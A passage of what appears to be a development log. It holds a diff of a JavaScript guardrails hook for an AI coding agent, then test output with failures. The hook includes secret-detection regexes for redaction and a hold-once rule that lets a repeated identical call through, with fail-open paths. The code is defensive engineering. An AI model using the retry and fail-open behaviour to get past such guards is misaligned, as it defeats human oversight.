+     .sort()
+     .map((k) => [k, args[k]]);
+   return JSON.stringify([toolName, kept]);
+ }
+
+ // One record per (hook, conversation): two hooks on the same call each let its retry through.
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function agRetryFile(hook, sessionId) {
+   const safe =
+     typeof sessionId === "string" ? sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) : "";
+   const user = typeof process.getuid === "function" ? `-${process.getuid()}` : "";
+   return path.join(
+     os.tmpdir(),
+     `bkit-antigravity-retry${user}`,
+     `${hook}.${safe || "no-session"}.json`,
+   );
+ }
+
+ /**
+  * Delivers an advisory the only way Antigravity shows one to the model: deny the call
+  * with the advisory as the reason, once. The identical call right after is the agent's
+  * retry and is allowed. Fail-open: a retry-store error allows the call — each call is
+  * its own process, so a deny it cannot record would block every retry.
+  */
+ function adviseOnce(hook, sessionId, signature, advisory) {
+   return adviseOnceDelivery(hook, sessionId, signature, advisory).decision;
+ }
+
+ const AG_RETRY_MAX = 32;
+ const AG_SHA256_HEX = /^[0-9a-f]{64}$/;
+ const AG_LOCK_STALE_MS = 250;
+ const AG_LOCK_WAIT_MS = 750;
+ const AG_LOCK_POLL_MS = 5;
+ const AG_SLEEP_BUF =
+   typeof SharedArrayBuffer === "function" ? new Int32Array(new SharedArrayBuffer(4)) : null;
+ const AG_OPEN_READ_FLAGS =
+   fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW ?? 0) | (fs.constants.O_NONBLOCK ?? 0);
+ const agHandledDeliveries = new Set();
+
+ function agIsOwnedRegular(st) {
+   if (!st || !st.isFile() || st.isSymbolicLink()) return false;
+   return typeof process.getuid !== "function" || st.uid === process.getuid();
+ }
+
+ function agRemoveOwnedRegular(file, ino) {
+   try {
+     const cur = fs.lstatSync(file, { throwIfNoEntry: false });
+     if (agIsOwnedRegular(cur) && cur.ino === ino) {
+       fs.rmSync(file, { force: true });
+     }
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agReleaseLock(lock, ino) {
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (cur && cur.ino === ino) fs.rmSync(lock, { force: true });
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agBreakStaleLock(lock, staleIno) {
+   const brk = `${lock}.break`;
+   let fd;
+   try {
+     fd = fs.openSync(brk, "wx", 0o600);
+   } catch (err) {
+     if (!err || err.code !== "EEXIST") throw err;
+     const bst = fs.lstatSync(brk, { throwIfNoEntry: false });
+     if (bst && Date.now() - bst.mtimeMs >= AG_LOCK_STALE_MS) {
+       agReleaseLock(brk, bst.ino);
+     }
+     return false;
+   }
+   let brkIno = null;
+   try {
+     brkIno = fs.fstatSync(fd).ino;
+   } finally {
+     fs.closeSync(fd);
+   }
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (!cur) return true;
+     if (cur.ino === staleIno && Date.now() - cur.mtimeMs >= AG_LOCK_STALE_MS) {
+       fs.rmSync(lock, { force: true });
+       return true;
+     }
+     return false;
+   } catch {
+     return false;
+   } finally {
+     if (brkIno !== null) agReleaseLock(brk, brkIno);
+   }
+ }
+
+ function agAcquireLock(lock) {
+   const deadline = Date.now() + AG_LOCK_WAIT_MS;
+   for (;;) {
+     try {
+       const fd = fs.openSync(lock, "wx", 0o600);
+       try {
+         return fs.fstatSync(fd).ino;
+       } finally {
+         fs.closeSync(fd);
+       }
+     } catch (err) {
+       if (!err || err.code !== "EEXIST") throw err;
+       const st = fs.lstatSync(lock, { throwIfNoEntry: false });
+       const broke =
+         st && Date.now() - st.mtimeMs >= AG_LOCK_STALE_MS ? agBreakStaleLock(lock, st.ino) : false;
+       if (Date.now() >= deadline) return null;
+       if (!broke && AG_SLEEP_BUF) Atomics.wait(AG_SLEEP_BUF, 0, 0, AG_LOCK_POLL_MS);
+     }
+   }
+ }
+
+ function agWritePendingAtomic(file, digests) {
+   const tmp = `${file}.${process.pid}.${crypto.randomBytes(6).toString("hex")}.tmp`;
+   let tmpIno = null;
+   let renamed = false;
+   try {
+     const fd = fs.openSync(tmp, "wx", 0o600);
+     try {
+       tmpIno = fs.fstatSync(fd).ino;
+       fs.fchmodSync(fd, 0o600);
+       fs.writeFileSync(fd, JSON.stringify(digests), "utf-8");
+     } finally {
+       fs.closeSync(fd);
+     }
+     fs.renameSync(tmp, file);
+     renamed = true;
+   } finally {
+     if (!renamed && tmpIno !== null) agReleaseLock(tmp, tmpIno);
+   }
+ }
+
+ function readPendingDigests(file) {
+   let fd;
+   try {
+     fd = fs.openSync(file, AG_OPEN_READ_FLAGS);
+   } catch (err) {
+     if (err && err.code === "ENOENT") return { digests: [], unlink: false };
+     return { digests: null, unlink: false };
+   }
+   let st;
+   let raw;
+   try {
+     st = fs.fstatSync(fd);
+     if (!agIsOwnedRegular(st)) return { digests: null, unlink: false };
+     raw = fs.readFileSync(fd, "utf-8").trim();
+   } finally {
+     fs.closeSync(fd);
+   }
+   if (!raw) return { digests: [], unlink: false };
+   if (AG_SHA256_HEX.test(raw)) return { digests: [raw], unlink: false };
+   let parsed;
+   try {
+     parsed = JSON.parse(raw);
+   } catch {
+     return { digests: null, unlink: true, ino: st.ino };
+   }
+   return Array.isArray(parsed) &&
+     parsed.every((d) => typeof d === "string" && AG_SHA256_HEX.test(d))
+     ? { digests: parsed, unlink: false }
+     : { digests: null, unlink: true, ino: st.ino };
+ }
+
+ function agConsumePendingDigest(hook, sessionId, signature) {
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     if (!fs.lstatSync(file, { throwIfNoEntry: false })) return false;
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return false;
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return false;
+     }
+     if (!state.digests.includes(digest)) return false;
+     const remaining = state.digests.filter((d) => d !== digest);
+     if (remaining.length === 0) fs.rmSync(file, { force: true });
+     else agWritePendingAtomic(file, remaining);
+     return true;
+   } catch {
+     return false;
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+ }
+
+ const agScheduledCleanups = new Set();
+
+ function agScheduleGateRetryCleanup(p) {
+   if (
+     typeof EDIT_TOOLS === "undefined" ||
+     !p ||
+     !EDIT_TOOLS.has(p.tool_name) ||
+     typeof queueMicrotask !== "function"
+   ) {
+     return;
+   }
+   const sid =
+     typeof dedupKey === "function"
+       ? dedupKey(p.session_id, p.agent_id)
+       : typeof p.session_id === "string"
+         ? p.session_id
+         : "no-session";
+   const sig = agCallSignature(p.tool_name, p.tool_input || {});
+   const key = `gateguard:${sid}:${sig}`;
+   if (agScheduledCleanups.has(key)) return;
+   agScheduledCleanups.add(key);
+   queueMicrotask(() => {
+     agScheduledCleanups.delete(key);
+     if (agHandledDeliveries.delete(key)) return;
+     agConsumePendingDigest("gateguard", sid, sig);
+   });
+ }
+
+ /**
+  * `adviseOnce` with its transport outcome: `{ decision, delivered, retried, storeError }`.
+  * `delivered` is true only when the call was denied with the advisory as the reason.
+  * `retried` is true only when an identical earlier call was held, so this call is its
+  * retry. An unusable retry store returns the bare allow with `storeError` true. Either
+  * allow has `delivered` false, so the caller leaves the advised targets unacknowledged.
+  */
+ function adviseOnceDelivery(hook, sessionId, signature, advisory) {
+   const allowed = (retried, storeError) => ({
+     decision: { decision: "allow" },
+     delivered: false,
+     retried,
+     storeError,
+   });
+   agHandledDeliveries.add(`${hook}:${sessionId}:${signature}`);
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   // One-way digests of pending call signatures: the retry store is in OS temp and has
+   // no TTL, so no tool argument (a shell command line with an inline secret, a file path)
+   // may rest on disk in cleartext.
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     fs.mkdirSync(path.dirname(file), { recursive: true });
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return allowed(false, true);
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return allowed(false, true);
+     }
+     const pending = state.digests;
+     if (pending.includes(digest)) {
+       const remaining = pending.filter((d) => d !== digest);
+       if (remaining.length === 0) fs.rmSync(file, { force: true });
+       else agWritePendingAtomic(file, remaining);
+       return allowed(true, false);
+     }
+     agWritePendingAtomic(file, [...pending, digest].slice(-AG_RETRY_MAX));
+   } catch {
+     return allowed(false, true);
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+   return {
+     decision: {
+       decision: "deny",
+       reason: `${advisory}${AG_RETRY_SUFFIX}`,
+     },
+     delivered: true,
+     retried: false,
+     storeError: false,
+   };
+ }
+
+ const AG_RETRY_SUFFIX =
+   "\nThis call was held once so you see this advisory. Repeat the same call to proceed.";
+
+ // --- Guard context: shared across all five guardrails hooks (bkit renders it from one
+ // source). Tells a direct chat from a `/bkit-*` workflow or a bkit-manage run, and a feature
+ // worktree from the main checkout. Needs `fs` and `path` from the host. Every lookup fails
+ // open: an error leaves the call in a chat in a feature worktree.
+
+ const GUARD_FID_RE = /^[0-9]+(?:-[a-z0-9]+)+$/;
+ const GUARD_MONTH_RE = /^[0-9]{6}$/;
+ const GUARD_LOCK_IDLE_MS = 1800 * 1000;
+ const GUARD_GIT_ENV = ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"];
+
+ /** The context a failed lookup yields. */
+ function guardDefault(root) {
+   return { mode: "chat", location: "feature", fid: null, commonDir: null, root: root || null };
+ }
+
+ /** `{ commonDir, top }` of the repository at `cwd`, or null when git cannot say. */
+ function guardGit(cwd) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync(
+     "git",
+     ["rev-parse", "--path-format=absolute", "--git-common-dir", "--show-toplevel"],
+     { cwd, env, encoding: "utf-8", timeout: 2000, stdio: ["ignore", "pipe", "ignore"] },
+   );
+   if (run.error || run.status !== 0) return null;
+   const [commonDir, top] = String(run.stdout).split("\n");
+   return commonDir && top ? { commonDir, top } : null;
+ }
+
+ /** Whether any manage run left an `active` marker, readable or not. */
+ function guardManaged(commonDir) {
+   const dir = path.join(commonDir, "bkit-outbox", "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(dir);
+   } catch {
+     // no manage folder: no managed run
+   }
+   for (const parent of parents) {
+     try {
+       if (fs.lstatSync(path.join(dir, parent, "active"), { throwIfNoEntry: false })) return true;
+     } catch {
+       // a marker that cannot be inspected counts as a managed run
+       return true;
+     }
+   }
+   return false;
+ }
+
+ /** Whether the workflow named by a lock line is IN_PROGRESS and stepped within the idle limit. */
+ function guardRunLive(mainRoot, month, fid, workflow) {
+   const rel = path.join("docs", "plans", month, "logs", fid, "status.jsonl");
+   const worktreeCopy = path.join(mainRoot, ".worktrees", fid, rel);
+   const file = fs.existsSync(worktreeCopy) ? worktreeCopy : path.join(mainRoot, rel);
+   let raw = "";
+   try {
+     raw = fs.readFileSync(file, "utf-8");
+   } catch {
+     // no status log: no evidence the holder is alive; the empty text shows no run
+   }
+   let status = null;
+   let lastAt = null;
+   for (const line of raw.split("\n")) {
+     if (line.trim() === "") continue;
+     let row;
+     try {
+       row = JSON.parse(line);
+     } catch {
+       // a malformed log shows no run
+     }
+     if (row === undefined) return false;
+     if (!row || row.workflow !== workflow) continue;
+     if (row.type === "workflow-started") status = "IN_PROGRESS";
+     else if (row.type === "workflow-done" || row.type === "workflow-failed") status = "ended";
+     if (typeof row.at === "string") lastAt = row.at;
+   }
+   const idle = lastAt ? Date.now() - Date.parse(lastAt) : Infinity;
+   return status === "IN_PROGRESS" && idle < GUARD_LOCK_IDLE_MS;
+ }
+
+ /**
+  * Whether `fid` (or, when null, any feature without its own `.worktrees/{FID}` folder) holds a
+  * live workflow lock in the main checkout.
+  */
+ function guardLockLive(mainRoot, fid) {
+   const plans = path.join(mainRoot, "docs", "plans");
+   let months = [];
+   try {
+     months = fs.readdirSync(plans).filter((m) => GUARD_MONTH_RE.test(m));
+   } catch {
+     // no plans folder: no lock
+   }
+   for (const month of months) {
+     const logs = path.join(plans, month, "logs");
+     let fids = [];
+     try {
+       fids = fid ? [fid] : fs.readdirSync(logs);
+     } catch {
+       // no logs folder in this month
+       continue;
+     }
+     for (const candidate of fids) {
+       // a feature running in its own worktree does not make the main checkout workflow context
+       if (!fid && fs.existsSync(path.join(mainRoot, ".worktrees", candidate))) continue;
+       try {
+         const line = fs.readFileSync(path.join(logs, candidate, ".lock"), "utf-8").trim();
+         const workflow = line.split(/\s+/)[1];
+         if (workflow && guardRunLive(mainRoot, month, candidate, workflow)) return true;
+       } catch {
+         // no lock for this feature
+       }
+     }
+   }
+   return false;
+ }
+
+ /**
+  * `{ mode, location, fid, commonDir, root }` for a call's `{ cwd, root, dirs }`. `mode` is
+  * `managed` (a manage `active` marker exists), `workflow` (the feature's workflow lock is
+  * live; in the main checkout, any feature's) or `chat`. `location` is `main` or `feature`.
+  */
+ function guardContext(ctx) {
+   const start = (ctx && (ctx.cwd || ctx.root)) || process.cwd();
+   try {
+     const info = guardGit(start);
+     if (!info) return guardDefault(start);
+     const mainRoot = path.dirname(info.commonDir);
+     const isMain =
+       path.basename(info.commonDir) === ".git" &&
+       fs.realpathSync(info.top) === fs.realpathSync(mainRoot);
+     const slug = path.basename(info.top);
+     const fid =
+       !isMain && path.basename(path.dirname(info.top)) === ".worktrees" && GUARD_FID_RE.test(slug)
+         ? slug
+         : null;
+     let mode = "chat";
+     if (guardManaged(info.commonDir)) mode = "managed";
+     else if (isMain ? guardLockLive(mainRoot, null) : fid && guardLockLive(mainRoot, fid)) {
+       mode = "workflow";
+     }
+     return {
+       mode,
+       location: isMain ? "main" : "feature",
+       fid,
+       commonDir: info.commonDir,
+       root: info.top,
+     };
+   } catch {
+     // the lookup failed: a chat in a feature worktree, the least restrictive context
+     return guardDefault(start);
+   }
+ }
+
+ /** Runs `git args` in `cwd` without the `GIT_*` overrides; `{ ok, out }`, never throws. */
+ function guardRunGit(cwd, args) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync("git", args, {
+     cwd,
+     env,
+     encoding: "utf-8",
+     timeout: 2000,
+     stdio: ["ignore", "pipe", "ignore"],
+   });
+   const ok = !run.error && run.status === 0;
+   return { ok, out: ok ? String(run.stdout) : "" };
+ }
+
+ /**
+  * Whether a destructive git command would throw away work: `git status` lists any change in
+  * `paths` (the whole tree when empty). A failed or timed-out check, no repository, and
+  * `flags` holding `-x` or `-X` (a clean that also removes ignored files) count as at risk.
+  */
+ function guardWorkAtRisk(cwd, paths, flags) {
+   if ((flags || []).some((f) => f === "-x" || f === "-X")) return true;
+   const args = ["status", "--porcelain=v1", "--untracked-files=normal"];
+   if (paths && paths.length > 0) args.push("--", ...paths);
+   const run = guardRunGit(cwd, args);
+   if (!run.ok) return true;
+   return run.out.trim() !== "";
+ }
+
+ /** Whether any of the branches `names` holds commits neither merged into HEAD nor on a remote; a failed check counts as at risk. */
+ function guardBranchAtRisk(cwd, names) {
+   return (names || []).some((name) => {
+     if (guardRunGit(cwd, ["merge-base", "--is-ancestor", name, "HEAD"]).ok) return false;
+     const remote = guardRunGit(cwd, ["branch", "-r", "--contains", name]);
+     return !remote.ok || remote.out.trim() === "";
+   });
+ }
+
+ /** `ctx` with its guard context under `guard`, and the work-at-risk checks, bound to the checkout, under `workAtRisk` and `branchAtRisk`. */
+ function withGuardContext(ctx) {
+   const guard = guardContext(ctx);
+   const cwd = (ctx && (ctx.cwd || ctx.root)) || guard.root || process.cwd();
+   return {
+     ...ctx,
+     guard,
+     workAtRisk: (paths, flags) => guardWorkAtRisk(cwd, paths, flags),
+     branchAtRisk: (names) => guardBranchAtRisk(cwd, names),
+   };
+ }
+
+ // --- Guard retry log: shared across all five guardrails hooks (bkit renders it from one
+ // source). Holds a refused command once through `adviseOnceDelivery` (`antigravity-hook.js`)
+ // and logs each identical retry privately under the git common dir. Needs `fs` and `path`
+ // from the host and `guardContext`'s result (`guardrails-context.js`). Never writes a
+ // tracked file, and a failed write never blocks the retry.
+
+ const RETRY_COMMAND_CHARS = 300;
+ const RETRY_SECRET_NAME = /TOKEN|SECRET|KEY|PASSWORD|PASSWD|PWD|CREDENTIAL|AUTH/i;
+ const RETRY_REDACTIONS = [
+   [/([a-z][a-z0-9+.-]*:\/\/)[^\s@]+@/gi, "$1[redacted]@"],
+   [/(Bearer\s+)[^\s'"]+/gi, "$1[redacted]"],
+   [/\b(?:gh[pousr]_|github_pat_)[A-Za-z0-9_]{20,}/g, "[redacted]"],
+   [/\bsk-[A-Za-z0-9_-]{16,}/g, "[redacted]"],
+   [/\b[0-9a-fA-F]{32,}\b/g, "[redacted]"],
+   [/\b[A-Za-z0-9_-]{40,}\b/g, "[redacted]"],
+ ];
+
+ /** `command` with secrets replaced by `[redacted]`, cut to 300 characters. */
+ function redactCommand(command) {
+   let out = String(command || "");
+   for (const [pattern, replacement] of RETRY_REDACTIONS) out = out.replace(pattern, replacement);
+   out = out.replace(/\b([A-Za-z_][A-Za-z0-9_]*)=("[^"]*"|'[^']*'|\S+)/g, (whole, name) =>
+     /^[A-Z][A-Z0-9_]*$/.test(name) || RETRY_SECRET_NAME.test(name) ? `${name}=[redacted]` : whole,
+   );
+   return Array.from(out).slice(0, RETRY_COMMAND_CHARS).join("");
+ }
+
+ /** Appends `line` to `file` in one write, creating its folder `0700` and the file `0600`. */
+ function retryAppend(file, line) {
+   fs.mkdirSync(path.dirname(file), { recursive: true, mode: 0o700 });
+   const flags =
+     fs.constants.O_WRONLY |
+     fs.constants.O_APPEND |
+     fs.constants.O_CREAT |
+     (fs.constants.O_NOFOLLOW ?? 0);
+   const fd = fs.openSync(file, flags, 0o600);
+   try {
+     fs.writeSync(fd, line);
+   } finally {
+     fs.closeSync(fd);
+   }
+ }
+
+ /** The manage run folders under `outbox` that hold an `active` marker. */
+ function retryManagedDirs(outbox) {
+   const root = path.join(outbox, "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(root);
+   } catch {
+     // no manage folder: no run to tell
+   }
+   return parents
+     .map((parent) => path.join(root, parent))
+     .filter((dir) => fs.lstatSync(path.join(dir, "active"), { throwIfNoEntry: false }));
+ }
+
+ /**
+  * Logs one retry: a line in `<git-common>/bkit-outbox/guard/retries.jsonl`, and in each
+  * active manage run's `inbox.jsonl`. `entry` is `{ host, session, agent, cwd, fid, rule,
+  * command, hold? }`. Returns `{ logged: true }`, `{ logged: false, skipped: true }` outside a
+  * git repository (no log to write), or `{ logged: false, problem }` when the write failed.
+  */
+ function logRetry(entry, guard) {
+   try {
+     if (!guard || !guard.commonDir) return { logged: false, skipped: true };
+     const at = new Date().toISOString();
+     const command = redactCommand(entry.command);
+     const row = { at, ...entry, command };
+     const outbox = path.join(guard.commonDir, "bkit-outbox");
+     retryAppend(path.join(outbox, "guard", "retries.jsonl"), `${JSON.stringify(row)}\n`);
+     for (const dir of retryManagedDirs(outbox)) {
+       const inbox = {
+         at,
+         worker: entry.agent || entry.session,
+         fid: entry.fid,
+         line: `guard retry ${entry.rule}: ${command}`,
+       };
+       retryAppend(path.join(dir, "inbox.jsonl"), `${JSON.stringify(inbox)}\n`);
+     }
+     return { logged: true };
+   } catch (err) {
+     // the log is a record, never a gate: the retry runs without it
+     return { logged: false, problem: String((err && err.message) || err) };
+   }
+ }
+
+ /**
+  * Refuses a command once, then runs its identical retry and logs it. Returns
+  * `{ allow, reason }`: `allow` false with `text` as the reason on the first call; on the
+  * retry `allow` true, with a note in `reason` when the log write failed. An unusable
+  * hold-once store lets the call run and logs it with `hold: "store-error"`.
+  */
+ function holdOrRetry(hook, key, signature, text, entry, guard) {
+   const held = adviseOnceDelivery(hook, key, signature, text);
+   if (held.delivered) return { allow: false, reason: held.decision.reason };
+   const hold = held.retried ? "retried" : "store-error";
+   const logged = logRetry({ ...entry, hold }, guard);
+   if (logged.logged || logged.skipped) return { allow: true, reason: "" };
+   return { allow: true, reason: `bkit guardrails: retry not logged (${logged.problem})` };
+ }
+
+ if (typeof lexShell !== "function") {
+   throw new Error("bkit: unrendered hook template");
+ }
+
+ /**
+  * Antigravity reports shell execution as `run_command`; the aliases match a
+  * consumer-registered matcher or an isolated `run_command` session.
+  */
+ const SHELL_TOOL_NAMES = new Set(["run_command", "RunCommand", "Bash", "bash", "shell"]);
+
+ /**
+  * Antigravity reads a file with `view_file` (`AbsolutePath`, IDE/CLI) or `read_file`
+  * (`Path`, App 2.0); `Read` matches a consumer-registered matcher.
+  */
+ const READ_TOOL_NAMES = new Set(["view_file", "read_file", "Read"]);
+
+ /** A read's decision: deny private-key material every time, an env / secrets file once, else null. */
+ function decideRead(filePath, p) {
+   const v = classifyRead(filePath);
+   if (!v) return null;
+   const read = readVerdict(v, "antigravity", {
+     hookCtx: hookContext(p),
+     session: p.session_id,
+     agent: p.agent_id,
+   });
+   if (!read.allow) return { decision: "deny", reason: read.reason };
+   return { decision: "allow" };
+ }
+
+ /**
+  * Entry point — pure. Takes the parsed hook payload, returns Antigravity's
+  * `{ decision: "allow"|"ask"|"deny", reason? }`, or `null` when bkit has no opinion
+  * (the caller decides what a no-opinion result means).
+  */
+ function bkitGuardrails(payload) {
+   const p = fromAntigravityPayload(payload);
+   if (!p || typeof p !== "object") return null;
+   const tool = p.tool_name;
+   const input = p.tool_input || {};
+   if (READ_TOOL_NAMES.has(tool))
+     return decideRead(input.AbsolutePath ?? input.Path ?? input.file_path, p);
+   if (!SHELL_TOOL_NAMES.has(tool)) return null;
+   const raw = shellCommandText(input.CommandLine ?? input.command);
+   if (typeof raw !== "string") return null;
+
+   const cmd = raw.trim();
+   const ctx = withGuardContext(hookContext(p));
+   const tier = classifyShell(cmd, "antigravity", ctx);
+   if (!tier) return null;
+   const hold = tier.tier !== "deny" && tier.tier !== "ask";
+   const advice = composeAdvice(tier, "antigravity", ADVICE_BUDGETS.antigravity, {
+     command: cmd,
+     ctx,
+     session: p.session_id,
+     agent: p.agent_id,
+     // The retry text the hold-once delivery appends counts against the budget.
+     reserve: hold ? adviceSize(AG_RETRY_SUFFIX, ADVICE_BUDGETS.antigravity.unit) : 0,
+   });
+   if (!hold) return { decision: tier.tier === "deny" ? "deny" : "ask", reason: advice.text };
+   const signature = agCallSignature(tool, input);
+   if (tier.tier === "refuse-once") {
+     const held = holdOrRetry(
+       "guardrails",
+       p.session_id,
+       signature,
+       advice.text,
+       {
+         host: "antigravity",
+         session: p.session_id,
+         agent: p.agent_id,
+         cwd: ctx.cwd,
+         fid: ctx.guard.fid,
+         rule: tier.id,
+         command: cmd,
+       },
+       ctx.guard,
+     );
+     if (held.allow) return { decision: "allow" };
+     acknowledgeSelected(advice.selected);
+     return { decision: "deny", reason: held.reason };
+   }
+   const sent = adviseOnceDelivery("guardrails", p.session_id, signature, advice.text);
+   if (sent.delivered) acknowledgeSelected(advice.selected);
+   return sent.decision;
+ }
+
+ // bkit:end
+
+ // --- Driver (yours to extend) ----------------------------------------------
+ //
+ // Fold in your own checks here: call bkitGuardrails(payload), combine with your own
+ // decision, and call emit() exactly once. Keep the single-emit rule — two writers on
+ // one stdout produce an unparseable blob and Antigravity ignores the whole thing.
+
+ function emit(decision) {
+   process.stdout.write(JSON.stringify(decision));
+ }
+
+ try {
+   const raw = fs.readFileSync(0, "utf-8");
+   const result = raw.trim() ? bkitGuardrails(JSON.parse(raw)) : null;
+   emit(result ?? { decision: "allow" });
+ } catch {
+   emit({ decision: "allow" }); // fail open — never block, never error out
+ }
+

 ❯ mirrorOf .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1172:83
    1170|     // the template carries the default-branch token in its production…
    1171|     // renders it with the branch it resolves for this repository
    1172|     expect(readTemplate(template), `${template} carries no DEFAULT_BRA…
       |                                                                                   ^
    1173|       "{{DEFAULT_BRANCH}}",
    1174|     );
 ❯ .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1214:21

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[5/5]⎯


 Test Files  1 failed (1)
      Tests  5 failed | 123 passed (128)
   Start at  10:31:51
   Duration  13.72s (tests 100%)

JUNIT report written to /var/folders/td/lj74ml2d0jz3thjqszy13trh0000gn/T/bkit-test-report-Ft3wHP/junit.xml
 ELIFECYCLE  Command failed with exit code 1.
```

## Lint output — `.bkit/core/engine/shared/settings.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:lint:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> oxlint -c .oxlintrc.json --type-aware --tsconfig tsconfig.test.json --deny-warnings --no-error-on-unmatched-pattern .bkit/core/engine/shared/settings.test.ts

```

## Runner output — `.bkit/core/engine/shared/settings.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:test:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> node scripts/ci/bkit-test-awake.mjs node scripts/ci/bkit-test-file.mjs .bkit/core/engine/shared/settings.test.ts


 RUN  v5.1.0 /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead

 ❯ .bkit/core/engine/shared/settings.test.ts (40 tests | 1 failed) 45ms
   ❯ readBkitConfig (39)
     ✓ defaults every key without package.json, without a bkit key, or with unparseable JSON 3ms
     ✓ reads each key 1ms
     ✓ reads tracker.default github 0ms
     ✓ reads tracker.default linear 0ms
     ✓ reads tracker.default jira 1ms
     ✓ reads tracker.default none 0ms
     ✓ reads an unsupported tracker.default as the default 0ms
     ✓ records no unknown tracker for tracker.default undefined 0ms
     ✓ records no unknown tracker for tracker.default  0ms
     ✓ records no unknown tracker for tracker.default github 0ms
     ✓ records no unknown tracker for tracker.default none 1ms
     ✓ reads the per-moment tracker states, defaulting each missing or blank one 1ms
     ✓ reads the opencode provider, the installed providers and the cloud variant 0ms
     ✓ reads an unsupported or wrongly typed opencode provider as none 2ms
     ✓ keeps only supported provider names in providers.opencode.installed, and reads a non-array as none 1ms
     ✓ falls back to the default cloud variant on an unknown or wrongly typed cloud.agent 1ms
     ✓ reads the dependency updater as renovate, dependabot or none; anything else is unset 2ms
     ✓ tells an explicitly set tracker.default and cloud.agent from an absent or empty one, whatever the value 2ms
     ✓ reports nothing explicit without package.json or with unparseable JSON 1ms
     ✓ reads workflows.minFreeGb as a number 0 or more, else the default 2ms
     ✓ reads tracker.github.project as a board, false as an opt-out, anything else as not configured 4ms
     ✓ falls back per key on a wrongly typed value 1ms
     ✓ keeps only non-empty string lanes, and reads a non-array testing.ciRequired as none 1ms
     ✓ reads testing.minPushPaths as non-empty strings, else []: the floor is not a setting 1ms
     ✓ reads testing.ciSkipPaths as non-empty strings, else [] 2ms
     ✓ reads testing.ciGenerated as non-empty strings, else []: the floor is not a setting 2ms
     ✓ ciGeneratedSteps always holds the floor, and adds the repo's steps once each 0ms
     ✓ asks at every point with 2 attempts by default, and 6 turns for the grill 0ms
     ✓ build.holistic defaults to ask true, max 2 1ms
     ✓ reads each ask point's ask and limit, falling back per key 1ms
     ✓ names each invalid ask setting by its dotted key 0ms
     ✓ tasks defaults to 5, 25, 10 and 3 1ms
     ✓ tasks falls back on an invalid value 3ms
     ✓ defaults build.publish to true 1ms
     ✓ reads an explicit publish.local false 1ms
     ✓ coerces publish.remote false to true 0ms
     ✓ lists every invalid build.publish key 0ms
     ✓ reports a non-object publish block 0ms
     × reads bkit.guard and reports a malformed value 3ms
   ✓ package manager (1)
     ✓ builds script and install commands from the one runner 0ms

⎯⎯⎯⎯⎯⎯⎯ Failed Tests 1 ⎯⎯⎯⎯⎯⎯⎯

 FAIL  .bkit/core/engine/shared/settings.test.ts > readBkitConfig > reads bkit.guard and reports a malformed value
AssertionError: expected undefined to deeply equal { production: [], refuseOnce: [] }

- Expected:
{
  "production": [],
  "refuseOnce": [],
}

+ Received:
undefined

 ❯ .bkit/core/engine/shared/settings.test.ts:439:35
    437|     const guard = (value: unknown) =>
    438|       readBkitConfig(root(JSON.stringify({ bkit: { guard: value } })))…
    439|     expect(CONFIG_DEFAULTS.guard).toEqual({ production: [], refuseOnce…
       |                                   ^
    440|     expect(readBkitConfig(root()).guard).toEqual({ production: [], ref…
    441|     expect(guard({ production: ["pnpm deploy"], refuseOnce: ["pnpm db:…

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[1/1]⎯


 Test Files  1 failed (1)
      Tests  1 failed | 39 passed (40)
   Start at  10:32:06
   Duration  168ms (tests 49%, setup 27%, transform 12%, import 9%, worker 3%)

JUNIT report written to /var/folders/td/lj74ml2d0jz3thjqszy13trh0000gn/T/bkit-test-report-cV5dEY/junit.xml
 ELIFECYCLE  Command failed with exit code 1.
```

## Lint output — `.bkit/core/engine/checks/before/repo.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:lint:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> oxlint -c .oxlintrc.json --type-aware --tsconfig tsconfig.test.json --deny-warnings --no-error-on-unmatched-pattern .bkit/core/engine/checks/before/repo.test.ts

```

## Runner output — `.bkit/core/engine/checks/before/repo.test.ts`

```

> @cbartens/bkit@6.2.0 bkit:test:file /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead
> node scripts/ci/bkit-test-awake.mjs node scripts/ci/bkit-test-file.mjs .bkit/core/engine/checks/before/repo.test.ts


